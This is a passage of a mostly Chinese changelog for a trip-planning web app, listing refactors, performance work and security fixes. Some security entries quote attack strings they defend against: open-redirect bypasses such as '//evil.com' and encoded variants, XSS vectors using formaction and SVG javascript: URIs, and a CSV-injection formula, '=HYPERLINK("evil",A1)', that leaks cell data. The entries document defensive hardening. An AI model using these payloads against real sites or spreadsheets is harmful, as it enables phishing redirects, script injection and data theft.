- 19/19 既有 impacted API tests 過。2221/2221 unit 過。

**Round 5c 留 follow-up（更大手術）**

- `_middleware.ts` Bearer skip CSRF (XSS-stolen token bypass Origin) —
  defense-in-depth Origin check 即使有 Bearer
- `oauth/authorize.ts` `prompt=consent` 不 invalidate consent — scope
  escalation 需要 step-up auth 或 per-user max-scope cap
- `entries/[num]/entries.ts` POST + `entries/[eid]/copy.ts` +
  `entries/[eid]/trip-pois.ts` — 3 個 non-atomic write violation，
  collect statements into single `db.batch([...])` 避免「master 不存在」
  invariant break
- `entries/[eid].ts` SQL error swallow — re-classify UNIQUE / FK constraint
  to 409 instead of 503
- `account/connected-apps/[client_id].ts` revoke 加 cascade refresh-token
  revoke parity

## [2.33.41] - 2026-05-24

**CRITICAL security fix — `/api/trips/:id/*` anonymous-read hole**

Security audit (functions/api/ round 1) confirmed by both code-reviewer +
security-auditor agents：`_middleware.ts:413-417` 對所有 `GET /api/trips/**`
直接 bypass auth，而下游 GET handlers 沒做 `published=1 OR hasPermission`
check。意思：**任何人 enumerate tripId 即可讀全行程（含 doc 航班 / hotel
POI / 緊急聯絡）**。tripId 是 user-chosen lowercase slug
(`^[a-z0-9-]+$/`)，極易猜（`tokyo-2026` / `okinawa-jul` 等）。

**Fix**

- 新 `functions/api/_auth.ts::requireTripReadAccess(db, auth, tripId)`
  helper:
  - SELECT `trips.published`
  - 不存在 → throw `DATA_NOT_FOUND` (404)
  - `published=1` → allow (anonymous OK，public share semantics)
  - `published=0` + `!auth` → throw `PERM_DENIED` (403)
  - `published=0` + auth → 走 `hasPermission` (admin / owner / member /
    viewer 任何 role 都允許 read)
  - 統一回 `PERM_DENIED` 而非 `AUTH_REQUIRED` 避免 enumerate published vs
    unpublished tripId (anti-enumeration)
- `_middleware.ts:415` 把 GET `/api/trips/**` 從 anon bypass 改為「attach
  `auth=null` 後 next()」，handler 自己 gate。
- 5 個 GET handler wire `requireTripReadAccess`:
  - `trips/[id].ts` (GET 單 trip)
  - `trips/[id]/days.ts` (GET days list summary + ?all=1 batch)
  - `trips/[id]/days/[num].ts` (GET 單 day detail)
  - `trips/[id]/docs/index.ts` (v2.33.35 batch endpoint)
  - `trips/[id]/docs/[type].ts` (single doc fetch)
  - `trips/[id]/segments/index.ts` (取代之前的 `requireAuth + hasPermission`，
    改為 published-aware；對齊其他 sibling handler)

**Behavior change**

- Previous: any `GET /api/trips/nope/days` → 200 + empty array
- Now: any `GET /api/trips/nope/days` → 404 DATA_NOT_FOUND

**Tests**

- 新 `tests/api/trips-read-access.integration.test.ts` — 13 case
  - published trip: 4 GET handler anon OK
  - unpublished trip: 6 GET handler anon → 403
  - unpublished + owner → 200, unpublished + non-member → 403
  - nonexistent → 404
- 既有 `days.integration.test.ts` 2 個「不存在 → 空陣列」 test 改為「→ 404」
  對齊新 contract。

**Round 5b 留 follow-up（其他 HIGH security finding）**

- `_middleware.ts` Bearer skip CSRF (XSS-stolen token bypass Origin)
- `permissions.ts` user-enumeration via response status diff (`permission_added`
  vs `invitation_sent`)
- `oauth/authorize.ts` `prompt=consent` 不 invalidate consent（scope escalation）
- `dev/apps.ts` `validateScopes` 接受 `admin` / `companion` scope（privilege
  escalation chain）
- `requests/[id]/events.ts:122` SSE CORS `*` header
- 3 個 non-atomic write violation (entries POST + copy + alternates)
- 缺 per-IP rate limit on `/api/route` / `/api/poi-search` / `/api/reports`
  (paid quota DoS)

## [2.33.40] - 2026-05-24

**src/hooks/ review round 2 — IMPORTANT fixes + coverage**

延續 v2.33.39 (round 1 CRITICAL+HIGH+MED+LOW)，本 PR 處理 round 1 留下的
IMPORTANT 問題與 top test gap。

**IMPORTANT fixes**

- `useDarkMode`: 拔 double `readColorMode()` 初始 call（2 個 useState
  initializer 各跑一次 localStorage 讀）→ 改用 `resolveDark(colorMode)`
  共享 first init 結果。
- `useChatPagination`: `setMessages` / `rowToMessages` / `isInflightStatus`
  / `onInitialResume` / `setHistoryLoading` 5 個 callback stash 到 ref。
  之前依賴「caller 傳穩定 ref」隱性 contract，ChatPage.tsx 任何 inline
  arrow drift 都會 silently stale closure。
- `usePullToRefresh`: `onRefresh` stash 到 ref，不再放 effect deps —
  inline arrow 不會每 parent render 重新綁 4 個 touch listener。
- `usePlacesAutocomplete`: 加 LRU cap 50 entries — SPA-lifetime Map
  原本無界限長期 typing 後變幾百個 entry。新 `cacheGet()` (touch =
  re-insert) / `cacheSet()` (FIFO evict)。

**Tests (2 new files, +13 cases)**

- `tests/unit/use-permissions.test.tsx` — 6 case (happy / empty tripId /
  401 / 403 / invitation fail graceful / race guard via currentTripIdRef)
  — top-2 zero-test gap，CollabSheet 加載核心。
- `tests/unit/use-dark-mode-body-class.test.tsx` — 7 case body.dark class
  effect (default / saved dark / saved light / setColorMode 切換 /
  toggleDark / legacy backfill) — v2.31.25 regression guard。

**Skipped from round 1 IMPORTANT list (rationale)**

- `useTripSegments` unused state when `fromCtx` non-null — context-命中
  時 useState/useMemo trivial cost (empty Map)，restructure 為 split hook
  成本高於收益。保留註解。
- `useNavigateBack` history.length unreliable — `useNavigationType` 替
  代需 RouterProvider context 全頁面 audit + 共用 fallback 策略，留
  follow-up PR。
- `useTrip.refetchDay` 測試 + `usePoiSearch` 完整測試 — round 4.6 PR
  繼續。

2221/2221 unit pass (+13)。

## [2.33.39] - 2026-05-24

**Security + stability — `src/hooks/` review round 1**

3-agent `/simplify` review on `src/hooks/` 24 檔 / 2650 LOC。本 PR 撿
CRITICAL + HIGH + MED finding 加 top auth-gate test gap：

**Critical**

- `useGoogleMap`: `flyTo` / `fitBounds` 加 `useCallback` 包 `[map]` deps。
  之前每父 render 都產新 closure，`OceanMap.tsx` fitBounds effect 把它放在
  deps 裡會每 render re-fire fitBounds — 每 state 變動地圖重新 fit。
- `useTrip.fetchDay`: 拔掉 `allDaysRef.current[dayNum] = day` 直接 mutate
  ref，改用 `setAllDays((prev) => ...)` single writer。之前 caller 讀 React
  state 看不到 cache fill；switchDay 後手動補 setAllDays，其它 caller 失準。

**Security (HIGH)**

- `useGoogleMap`: `mapId` 從 hardcoded `'DEMO_MAP_ID'` 改 env
  `VITE_GOOGLE_MAPS_MAP_ID` (fallback DEMO_MAP_ID 維持 dev 體驗)。Google
  共享 demo ID 在 prod 列為可隨時停用 + 無 analytics 隔離。
- 新 `src/lib/redirect.ts` `sanitizeRedirectAfter()` — 之前 `LoginPage.tsx`
  inline 只擋 `//evil`，漏：
  - 反斜線 `/\evil.com`（部分瀏覽器 normalize）
  - URL-encoded `/%2f%2fevil.com` / `/%5cevil.com`
  - whitespace-prefixed `  //evil.com`（browser nav 前 trim）

**Security (MED)**

- `useRequestSSE`:
  - 新 `narrowStatus()` / `narrowProcessedBy()` runtime guard — `status` /
    `processedBy` 不再 blind cast。malformed JSON / compromised proxy → 不
    branch on 未知字串 → UI 不會 silent hang。
  - 新 `clampErrorMessage()` 500 char cap + strip newline，防 multi-MB blast
    或未來 markdown render 路徑變 stored-DOM-XSS。
  - `pollOnce` 立即 fire 一次（之前要等 30s 第一次 poll）— AI 健檢可能 7s
    SSE silent-fail 就完成，user 不再等 30s。
- `usePoiSearch.ts` / `useRoute.ts` 改走 `apiFetchRaw` 而非 bare `fetch`
  — 對齊 sibling hook，重新接上 `reportFetchResult` → useOnlineStatus
  ledger。`useRoute` 同時加 polyline shape 驗證（IndexedDB cache 100 entry
  cache-poisoning 風險）。
- `useOnlineStatus`: module-level callback singleton 改 `Set<callback>` —
  StrictMode dev double-mount / 多 instance 不再 last-mount-wins clobber。
- `useCurrentUser`: `cancelled` flag 換 `AbortController`，快速 reload()
  時 in-flight 真正 cancel，slower response 不會覆蓋。
- `useRequestSSE`: stale comment 「1s tick」改「1-minute tick」對齊
  `ELAPSED_TICK_MS = 60_000`。

**Security (LOW)**

- `usePlacesAutocomplete`: `crypto.randomUUID` 加 feature-detect — Safari
  < 15.4 + 部分 embedded browser 沒有，過去第一個 keystroke throw 整支
  AddCustomStopPage 死。session token 非 cryptographic，fallback time +
  Math.random 足夠。

**Tests (2 new files, 15 tests)**

- `tests/unit/redirect-sanitize.test.ts` — 10 case open-redirect 攻擊面
  + same-origin path / query / hash 接受。
- `tests/unit/use-require-auth.test.tsx` — 4 case auth gate
  (loading / authed / unauthed / query+hash encode)。

**Round 4 follow-up**

- 其餘 hook test gap (usePermissions / useTrip.refetchDay /
  usePoiSearch full / useDarkMode body-class effect)
- IMPORTANT: useChatPagination missing deps stale closure / useNavigateBack
  history.length unreliable / useTripSegments unused state / useDarkMode
  double initial read / useSheetBehavior 查詢 cache / useDragDrop sensor
  options stable / usePullToRefresh ref pattern / usePlacesAutocomplete
  LRU cap
- 開始下個 module: functions/api/ 或 src/components/

2208/2208 unit pass (+15 新 test)。

## [2.33.38] - 2026-05-24

**Round 3: LOW-priority finding cleanup — `src/lib/` review**

延續 v2.33.36 / v2.33.37 兩輪，本 PR 把 3-agent review 剩餘 LOW priority
finding 全部處理（含 audit 寫的「defense in depth」項目）。

**Hardening / defensive coding**

- `errors.ts`:
  - `ApiError.code` 增 64-char cap，防 malicious server 回 giant code 串字。
  - `sniffErrorCode` 改 anchored phrase patterns 取代 `includes` substring：
    - `「administered」` 不再誤命中 admin
    - 「已系統管理員處理過」不再誤命中 PERM_ADMIN_ONLY
    - 「encoding」需 word-boundary 才命中（非 `encoded` 等變形）
    - 「conflict」需 `\bconflict\b` 避免「conflictResolver」誤命中
  - JS `\b` 對 CJK 不適用（CJK 字符非 word char），改用 specific phrase。
- `localStorage.ts`:
  - 新 `isLsEntry()` type guard — 驗證 `{v, exp}` envelope shape（`exp`
    必須 finite number），同 origin 攻擊者寫入 malformed JSON 不會撐死。
  - `lsGet` 在 JSON.parse throw 時也 remove 壞 entry，省下後續 retry 解析。
  - `removeItem` 包 try/catch — Safari profile locked 情境也能繼續執行。
- `routes.ts`:
  - 新 `safeReturnTo()` helper 集中 redirect target 驗證：
    - 拒絕 protocol-relative `//evil.com`
    - 拒絕 absolute URL `https://evil.com`
    - 拒絕 backslash variant `/\\evil.com` (Safari open-redirect 歷史)
    - 拒絕 empty / non-string input
    - 只接受 same-origin `/path` 形式
- `poiSearchHelpers.ts`:
  - `poiMeta` `景點` fallback 改用 `POI_TYPE_LABELS.attraction`，避免
    將來 PR-1 canonical label 改名造成 drift。

**Dead code / cleanup**

- `constants.ts`: 移除 `EXTERNAL_NAVIGATION_URL_BASE`（grep 確認零 caller）。
- `drag-strategy.ts`: 新 `DEFAULT_START_MINUTES = 9 * 60` 取代
  `parseClockToMinutes(DEFAULT_START)!` non-null assertion + double-parse。
- `mapDay.ts`: 移除 `effGoogleRating` redundant `as { rating?... }` cast
  — `RawEntryPoi.rating` 早已 typed (line 104)。
- `lib/maps/region.ts`: `regionToCountryCode` 加 `@deprecated` JSDoc tag —
  零 production caller，僅留 `tests/unit/region-to-country-code.test.ts`
  為向後相容。

**New tests (3 files, 21 tests)**

- `tests/unit/routes-safe-return-to.test.ts` — 7 case
  (same-origin / protocol-relative / absolute URL / backslash / relative /
  empty / custom fallback)。
- `tests/unit/errors-code-cap.test.ts` — 8 case
  (64-char cap / 短 code / 6 個 sniff phrase pattern variant /
  「administered by user」false-positive regression)。
- `tests/unit/local-storage-shape.test.ts` — 8 case
  (broken JSON / missing exp / wrong-type exp / NaN exp / non-object payload /
  null payload / expired / lsRemove smoke test)。

2193/2193 unit suite green (+21 新 test)。

**Round 4 留 follow-up**

- runtime 反向依賴 (apiClient → useOnlineStatus, tripExport → Toast 的
  `showToast` callback) — 需注入 pattern 或 EventTarget
- 11 個剩餘 zero-test 檔: weather (257 LOC) / tripExport (272 LOC) /
  mapDay (313 LOC) / dayArtMapping / entryAction / sentry / sanitize 更全 /
  apiClient 完整 / parseUtcDate edges / events / maps/cache
- 開始下個 module: src/hooks/ 或 functions/api/

## [2.33.37] - 2026-05-24

**Architecture refactor + coverage — `src/lib/` review round 2**

延續 v2.33.36 round 1 fixes，本 PR 處理兩類 finding：
1. **反向依賴**：`src/lib/` 不該 import `src/components/` 或 `src/hooks/`
   (utility layer 應為 leaf module)。code-reviewer agent 點出 5 個 callsite。
2. **零測試 high-impact 檔**：test-engineer agent top-5 priority gap 中
   `poiCategory.ts` / `poiSearchHelpers.ts` / `travelMode.ts` 直接補 unit test。

**Architecture refactor**

- 新 `src/types/timeline.ts` — 9 個 timeline / map 共用 type 集中:
  `MapLocation` / `NavLocation` / `SouvenirItem` / `InfoBoxType` /
  `InfoBoxData` / `ShopData` / `GasStationDetail` / `TravelData` / `PoiPhoto`
  / `StopPoiOptionData` / `TimelineEntryData`。沒有 React import。
- 5 個檔改 import 路徑：
  - `src/lib/mapDay.ts` 從 4 個 `components/trip/*` import 7 個 type → 改取
    `src/types/timeline`。
  - `src/lib/timelineUtils.ts` `TimelineEntryData` 改取 `src/types/timeline`。
  - `src/components/trip/{TimelineEvent,MapLinks,InfoBox,Shop}.tsx` 移除
    local interface declaration 改 re-export from `src/types/timeline` 保留
    向後相容（既有 import path 不破）。
- 新 `src/lib/docKeys.ts` — `DOC_KEYS` const 從 `src/hooks/useTrip.ts` extract。
  `src/lib/tripExport.ts` 改 import lib path。`useTrip.ts` re-export 向後相容
  (DocKey 是 `(typeof DOC_KEYS)[number]`)。

留下的反向依賴（round 3 處理）：`apiClient.ts → hooks/useOnlineStatus`
(`reportFetchResult` 需要 React context-like 注入)、`tripExport.ts → 
components/shared/Toast` (`showToast` 同理)。這兩個是 runtime side-effect 不
是 pure type，需 callback 注入 pattern。

**New tests (3 files, 41 tests)**

- `tests/unit/poi-category.test.ts` — 27 case `mapNominatimCategory` mapping
  (hotel/restaurant/shopping/parking/transport/activity/attraction/fallback) +
  `POI_TYPE_LABELS` 8 個 canonical zh-TW label (含 hotel→飯店 PR-1 fix +
  transport→交通 v2.31.23 fix)。
- `tests/unit/poi-search-helpers.test.ts` — 24 case `matchCategory` /
  `poiTone` / `poiMeta` / `normalizeSearchResults` (strict shape validation
  + array vs `{ results: [...] }` 兩種 input shape + null/undefined fallback
  + missing place_id/name filter)。
- `tests/unit/travel-mode.test.ts` — 7 case canonical labels (開車/步行/大眾
  運輸) + icons (car/walking/bus) + 完整性 invariant。

2167/2167 unit suite green (+41)。

## [2.33.36] - 2026-05-23

**Security + stability hardening — `src/lib/` review round 1**

`/simplify` 後續 review，3 agent (code-reviewer + security-auditor +
test-engineer) 平行掃 `src/lib/` 32 檔。本 PR 撿 HIGH + MED 安全與穩定
findings 集中修；架構 refactor（拔 `lib/` → `components/` 反向 import）
與 test coverage 大批擴充留 round 2/3 PR。

**Security**

- `sanitize.ts` — XSS 攻擊面擴增：
  - URI-bearing attribute allowlist 從 `href|src|action` 擴到含 `formaction`
    / `xlink:href` / `srcset` / `poster` / `background` / `data` / `ping` /
    `cite`。漏掉的 `formaction` 過去可讓 `<button formaction="javascript:...">`
    繞 sanitize 跑 script。
  - 整支 `<svg>` 直接拔，消除 `<use href="javascript:...">` 變形攻擊面。
  - `style` attribute 整支拔（之前只 blocklist `expression(`/`javascript:`/
    `url(` 等 keyword），消除 `position:fixed;opacity:0` clickjacking 與
    `content:` CSS exfil 風險。chat / AI reply markdown 不需要 inline style。
- `apiClient.ts` — `Sentry.captureException` 上報 SYS_* 錯誤前先 scrub：
  - `path.split('?')[0]` 拔 query string（之前 `?email=…` / `?selected=…`
    會 leak PII 到 Sentry）。
  - `detail.replace(/[\r\n]+/g, ' ').slice(0, 200)` 限長 + 拔換行，避免
    backend SQL fragment / stack trace 透過 detail 流出。
- `errors.ts` — `ApiError.detail` constructor 同樣 cap 在 200 char + 拔換行。
  callers (`InvitePage:142` / `DeveloperAppNewPage:251` etc) 把 detail 直接
  toast 給 user，這層 cap 是底線防護。
- `tripExport.ts` — 兩個 export 漏洞：
  - filename：`a.download = \`${tripName}-${today}\`` 過去把 user-controlled
    `trip.name`（可含 `../`、CRLF、`:`）直接當檔名。Safari 歷史有過 path
    traversal in `download`。新 `safeFileBase()` strip path separators /
    control chars / Windows-reserved + cap 80 char。
  - CSV injection：cells 以 `=` / `+` / `-` / `@` / `\t` / `\r` 開頭被
    Excel / Google Sheets 當公式執行（`=HYPERLINK("evil",A1)` 可 exfil 其他
    cell）。新 `csvSafe()` 對這些 leading char 補單引號。

**Stability**

- `apiClient.ts` — 之前 `if (opts?.body) headers['Content-Type'] = 'application/json'`
  對 FormData / Blob / URLSearchParams body 強塞 JSON Content-Type → server
  parse fail。新邏輯只在 body 是 string 且 caller 沒帶 Content-Type 時補。
- `localStorage.ts`:
  - `lsSet` 包 try/catch + 回傳 boolean — Safari 私密模式 / QuotaExceeded
    過去直接 throw 在 `useEffect` 內導致 page 白屏。
  - `lsRenewAll` snapshot keys 先（避免 parallel tab remove 改變 indices）。
- `weather.ts` — Open-Meteo fetch 包 try/catch + `AbortSignal.timeout(8000)`，
  upstream hang 不再 stall awaiting render。
- `poiHours.ts` — `WEEKDAY_RE` 改非 stateful（每次 new RegExp）。之前依賴
  `lastIndex = 0` reset 才正確，未來若 export 共用會踩到 stateful bug。
- `tripExport.ts` — catch block 加 `console.error('[downloadTripFormat]', err)`，
  之前 `catch {}` 完全 swallow，user 看 toast「下載失敗」但無 console 可附 bug。

**Tests (4 new files, 32 new tests)**

- `tests/unit/sanitize-uri-attrs.test.ts` — 10 個 XSS attack vector regression
  (formaction / srcset / poster / background / data / ping / cite / svg /
  style / 大小寫 / target=_blank rel injection / SPA `/path` 保留)。
- `tests/unit/trip-export-safety.test.ts` — `safeFileBase` + `csvSafe` 行為
  pattern check + source-grep guard。
- `tests/unit/errors-detail-cap.test.ts` — 200 char cap + newline strip + 短
  detail pass through + undefined detail 保留。
- `tests/unit/api-client-content-type.test.ts` — GET 無 Content-Type / POST
  string JSON / POST FormData / POST URLSearchParams / caller-provided
  Content-Type 保留。
- 2126/2126 unit suite green (+32 新 test)。

**Round 2 / 3 留 follow-up**

- `mapDay.ts` + `timelineUtils.ts` 反向 import `components/trip/*` 應抽 type
  到 `src/types/timeline.ts`（架構，純 refactor 無 behavior change）。
- `tripExport.ts` 反向 import `DOC_KEYS` from `hooks/useTrip` 與 `showToast`
  from `components` 應 invert（callback pattern 或 throw）。
- 14 個 `src/lib/*` 檔零測試（含 `poiCategory.ts` PR-1 canonical / `travelMode.ts`
  PR-1 / `mapDay.ts` 313 LOC / `weather.ts` 257 LOC）— Round 3 補。

## [2.33.35] - 2026-05-23

**Perf (simplify PR-8): batch `GET /api/trips/:id/docs` endpoint**

`/simplify` efficiency finding: `useTrip` startup 對 5 個 doc_type 各打一次
`GET /api/trips/:id/docs/:type` = **5 個 sequential CF Function calls + 10
D1 queries**（每 type 一個 trip_docs SELECT + 一個 trip_doc_entries SELECT），
其中 4 個 callsite 對新 trip 永遠 404（trip_docs 還沒建）— 純浪費。

新增 batch endpoint `functions/api/trips/[id]/docs/index.ts`:

- `SELECT id, doc_type, title, updated_at FROM trip_docs WHERE trip_id = ?` (1 query)
- `SELECT * FROM trip_doc_entries WHERE doc_id IN (?,?,...)` (1 query)
- Group entries by doc_id in-memory
- Return `{ docs: { flights: DocData | null, checklist: ..., ... } }` —
  5 個 doc_type key 永遠 present，不存在的 doc 為 `null`，caller 不需
  per-doc catch `DATA_NOT_FOUND`

`src/hooks/useTrip.ts` `fetchAllDocs` 改為單一 batch call：

```ts
const res = await apiFetch<{ docs: Record<DocKey, DocData | null> }>(
  `/trips/${tripId}/docs`,
  { signal: controller.signal },
);
const next: Partial<Record<DocKey, DocData>> = {};
for (const key of DOC_KEYS) {
  const data = res.docs[key];
  if (data) next[key] = data;
}
setDocs((prev) => ({ ...prev, ...next }));
```

效能：5 個 CF Function calls + 10 D1 queries → **1 個 CF Function call + 2
D1 queries**。對「新 trip 5 連 404」的 cold path 改善尤其明顯（之前 5 個
404 都要付 CF Function 冷啟動 + Auth + D1 round-trip）。

寫路徑（`PUT /api/trips/:id/docs/:type`）維持原 single-doc 端點不變 —
寫一個 doc 不該觸發 batch 邏輯。

Test:
- `tests/api/docs.integration.test.ts` + 2 個 batch test（trip 含 docs 與
  trip 空 docs 兩 case）
- `tests/unit/use-trip-docs-404.test.tsx` 重寫對齊新 contract（5 個 case：
  all-null / 500 / 404 / 部分 null / 只 fire 1 次 regression guard）

Total 12 test pass。270/270 unit suite green。

## [2.33.34] - 2026-05-23

**Refactor (simplify PR-7): AddStopPage / ChangePoiPage extract shared poi-search helpers**

`/simplify` quality finding: AddStopPage / ChangePoiPage 100% 複製 8 個
constants/functions —
`REGION_OPTIONS` / `CATEGORY_TABS` / `matchCategory` / `normalizeSearchResults` /
`poiTone` / `poiMeta` / `PoiCardTone` / `Tab`。Drift 已存在：ChangePoi 的
`normalizeSearchResults` 是 cast-only，AddStop 的版本嚴格 type check。

Extract `src/lib/poiSearchHelpers.ts` exporting canonical（取嚴格版）:

- `REGION_OPTIONS` + `RegionOption` type
- `CATEGORY_TABS` + `PoiSearchCategory` type
- `PoiCardTone` + `PoiSearchTab` types
- `matchCategory()` + `normalizeSearchResults()` + `poiTone()` + `poiMeta()`

Both pages now `import { ... } from '../lib/poiSearchHelpers'` and drop
local definitions. ~150 LOC removed across the 2 pages.

**完整 component extraction** (`<PoiSearchTab>` / `<PoiFavoritesTab>` 共用
React component) 留 future PR — 涉及 React component restructure，本 PR
只做 pure function 收斂。

Test 同步:
- `add-stop-page-rating-and-title` / `add-stop-page-region-filter`: grep
  改 read poiSearchHelpers.ts source
- `change-poi-custom-tab`: 改驗 `type PoiSearchTab as Tab` import pattern

270 files / 2092 tests pass。

## [2.33.33] - 2026-05-23

**Refactor (simplify PR-6): apiFetch migration — 19 files / 31 callsites**

`/simplify` reuse finding: 30+ pages 用 raw `fetch('/api/...')` 繞過
`apiFetch` wrapper → 失去 offline-banner trigger (`reportFetchResult`) +
Sentry SYS_* 自動上報 + ApiError 結構化。

Migrated to `apiFetch` / `apiFetchRaw`：

- `src/pages/SessionsPage.tsx` (3 callsites)
- `src/pages/ConnectedAppsPage.tsx` (2)
- `src/pages/AccountPage.tsx` (1)
- `src/components/trip/TripHealthBanner.tsx` (1)
- `src/hooks/usePlacesAutocomplete.ts` (1)
- `src/pages/TripsListPage.tsx` (2)
- `src/pages/ChatPage.tsx` (3)
- `src/pages/MapPage.tsx` (2)
- `src/pages/GlobalMapPage.tsx` (2)
- `src/pages/AddStopPage.tsx` (1)
- `src/pages/DeveloperAppsPage.tsx` (1)
- `src/pages/DeveloperAppNewPage.tsx` (1)
- `src/pages/InvitePage.tsx` (2)
- `src/components/shared/ErrorPlaceholder.tsx` (2)
- `src/pages/LoginPage.tsx` (2 → apiFetchRaw for header inspection)
- `src/pages/SignupPage.tsx` (2)
- `src/pages/ForgotPasswordPage.tsx` (1)
- `src/pages/ResetPasswordPage.tsx` (1)
- `src/pages/EmailVerifyPendingPage.tsx` (1)

**Deferred**：`ExplorePage.tsx` poi-search 暫保留 raw fetch — test suite
mocks fetch directly with detailed payload assertions, 重構成本太高。

**Bug fix incidentally**：`ApiError.fromResponse` 現在同時讀 `error.detail`
與 `error.message`（之前只讀 detail，後端用 message 的 endpoint 失去
human-message detail）。

### Test 同步

- `tests/unit/account-page.test.tsx` 加 apiFetchRaw mock
- `tests/unit/chat-page-ai-avatar.test.tsx` mock 改 apiFetch path
- `tests/unit/error-placeholder.test.ts` Response 改 204
- `tests/unit/invite-page` / `developer-app-new-page` 等隨 detail 修正

vitest 270 files / 2092 tests pass。

## [2.33.32] - 2026-05-23

**Perf (simplify PR-5): recompute-travel backend N+1 fix**

`/simplify` efficiency finding: `POST /api/trips/:id/recompute-travel` 在
N-day trip 跑 N 個 `SELECT trip_entries WHERE day_id=?` sequential round
trips。30-day trip = 30 個 D1 round trips before Routes API 呼叫即開始
擦邊 CF Pages Functions 50/invocation subrequest 上限。

Fix：batch 成單一 `WHERE e.day_id IN (?,?,...)` query + in-memory group
by `day_id`，從 N round trips → 1。30-day trip 省 ~29 subrequests，安全
留出 budget 給 Routes calls。

無行為改動，純 SQL 改寫。270 files / 2092 tests pass (frontend);
`npm run test:api` 上 pre-existing miniflare EADDRNOTAVAIL fail 同 master
基線，與本 PR 無關。

## [2.33.31] - 2026-05-23

**Perf (simplify PR-4): useRequestSSE elapsedMs tick 1s → 60s**

`/simplify` efficiency finding: `useRequestSSE` tick `setElapsedMs` 每 1
秒一次，但 UI consumer (ChatPage:944-946) 只在 `>= 3 * 60 * 1000`
threshold 跟 `Math.floor(elapsedMs / 60_000)` 顯示分鐘。AI 健檢 5-15 分鐘
wait 期間 ChatPage 大子樹重 render **300-900 次** 全是 no-op。

Fix: `ELAPSED_TICK_MS` 從 `1_000` 改 `60_000`。UI 行為不變（3 min
threshold 與 minute display 都在 minute boundary 才變）。

Test：`use-request-sse.test.tsx` `elapsedMs ticks up` assertion 從每 5 s
改 minute boundary，新邏輯 60 s 內維持 0、60 s 後跳一次。

270 files / 2092 tests pass。

## [2.33.30] - 2026-05-23

**Chore (simplify PR-3): requireAuth codemod — 32 backend handlers**

`/simplify` agent finding: 32 個 handlers inline 2-line auth check
`const auth = getAuth(context); if (!auth) throw new AppError('AUTH_REQUIRED');`
when `_auth.ts` already exports `requireAuth(context)` that wraps the same
logic.

Codemod 把所有 callsite 改用 `requireAuth(context)`、補對應 import、
清理不再用的 `getAuth` / `AppError` import。`functions/api/trips.ts:185`
保留 `getAuth` 因為是 optional `auth?.isAdmin` 用途（不 throw）。

無行為改動。270 files / 2092 tests pass。tsc clean (frontend + functions).

## [2.33.29] - 2026-05-23

**Chore (simplify PR-2): scripts/lib/d1-client.js + load-env 統一**

`/simplify` agent finding: 4 個 script (`auth-cleanup` / `daily-check` /
`daily-report` / `provision-admin-cli-client`) 各自重寫 `loadEnvLocal` +
`queryD1`/`execD1`。原本的 `/^(\w+)=(.+)/` regex 不處理 values with `=`
in them（base64 / JWT / JSON），引發過 multi-line env bug。

Added:
- `scripts/lib/load-env.js` — CommonJS .env.local loader (indexOf 取代 regex,
  strip-quotes safe)
- `scripts/lib/d1-client.js` — shared `queryD1` (returns rows) + `execD1`
  (returns changes count) + `rawQuery` (returns full result)

Migrated:
- `scripts/auth-cleanup.js`：~45 LOC removed
- `scripts/daily-check.js`：~30 LOC removed（保留 `loadConfigYaml`）
- `scripts/daily-report.js`：~17 LOC removed
- `scripts/provision-admin-cli-client.js`：~16 LOC removed

無行為改動，純 dedupe。270 files / 2092 tests pass。

## [2.33.28] - 2026-05-23

**Chore (simplify PR-1): dedupe POI_TYPE_LABEL + MODE_LABEL stringly-typed sprawl**

`/simplify` agent 全 repo scan finding：TimelineRail / EditEntryPage 各
自定義 POI_TYPE_LABEL，hotel: '住宿' 與 canonical `POI_TYPE_LABELS` 的
'飯店' drift — 屬於 v2.31.23 同類 bug 家族 root cause。MODE_LABEL/ICON
也在 EditEntryPage 重複 canonical 3 modes。

Fix：
- 新增 `src/lib/travelMode.ts` exports `TravelMode` type + `TRAVEL_MODE_LABEL` + `TRAVEL_MODE_ICON`
- TimelineRail 改 import `POI_TYPE_LABELS` from `poiCategory.ts`，移除本地 POI_TYPE_LABEL
- EditEntryPage 同上，再 import `TRAVEL_MODE_LABEL/ICON` 取代本地 const
- TravelPill 用 `...TRAVEL_MODE_LABEL` spread 為 base，本地僅留 legacy
  alias (car/drive/walk/train/bus/...) 給 backend raw `entry.travel.type`

**User-facing diff**：TimelineRail / EditEntryPage 顯 hotel 類型景點時
標籤從「住宿」→「飯店」（對齊 /favorites 既有用法）。

vitest test `edit-entry-page.test.tsx:325` 同步 assertion 改「住宿」→「飯店」。

270 files / 2092 tests pass。

## [2.33.27] - 2026-05-23

**Fix: api-server daily-check race condition — 5/19 起 4 天沒 fire**

Symptom: `scripts/logs/daily-check/` 最後 report 在 2026-05-19，5/20-5/22
完全沒新 log。api-server process 仍 running（PID 98173, started 5/19 10am）。

Root cause: `hasActiveSession()` 用共用 `tripline-request-` prefix 不分
skill。`/tp-request` 排程在 :09 fire（10 min interval），`/tp-daily-check`
排程在 :10 fire（06:10 daily）— 兩者只差 60 秒，daily-check fire 時偵測到
`/tp-request` 剛 spawn 的 tmux session 還活著 → SKIP。

Log evidence:
```
[2026-05-20T22:09:42] Process loop started (skill: /tp-request)
[2026-05-20T22:09:45] Spawned tmux session: tripline-request-1779...
[2026-05-20T22:10:00] Process loop started (skill: /tp-daily-check)
[2026-05-20T22:10:00] Active session tripline-request-1779... still running, skip
```

每天 22:10 UTC（06:10 +0800）都重演同 race。

Fix（per-skill lock, not global）：

1. `sessionPrefixForSkill('/tp-request')` → `'tripline-tp-request-'`
   `sessionPrefixForSkill('/tp-daily-check')` → `'tripline-tp-daily-check-'`
2. `hasActiveSession(skillCommand?)` 接 optional filter — 只擋同 skill
3. spawn tmux session name 用 per-skill prefix
4. `isRunning` global boolean → `runningSkills: Set<string>` per-skill 鎖
5. `/health` endpoint 回 `{ running, runningSkills }`（boolean 保留兼容）
6. `/trigger` lock 只擋 `/tp-request`（per-skill）

兩個 skill **可平行跑** — claude REPL 兩個 instance 互不干擾，
daily-check audit 跟 request queue drain 是 disjoint workload。

Backward-compat：`hasActiveSession('/tp-request')` 仍辨識 legacy
`tripline-request-` prefix（api-server restart 過渡期）。

### Test

10 個 source-grep regression test (`tests/unit/api-server-per-skill-session.test.ts`)。
Vitest 270 files / 2092 tests pass。

### Deploy

Ship 後手動 `kill <api-server pid> && launchd / nohup restart api-server`
讓新 logic 上線。下次 06:10 +0800 daily-check 應正常 fire。

## [2.33.26] - 2026-05-23

**Feat: mobile e2e coverage for `/add-custom-stop` fullpage（v2.33.25 follow-up）**

v2.33.25 skip 了 4 個 AddStopPage tests on mobile（因 mobile 切自訂 tab 會
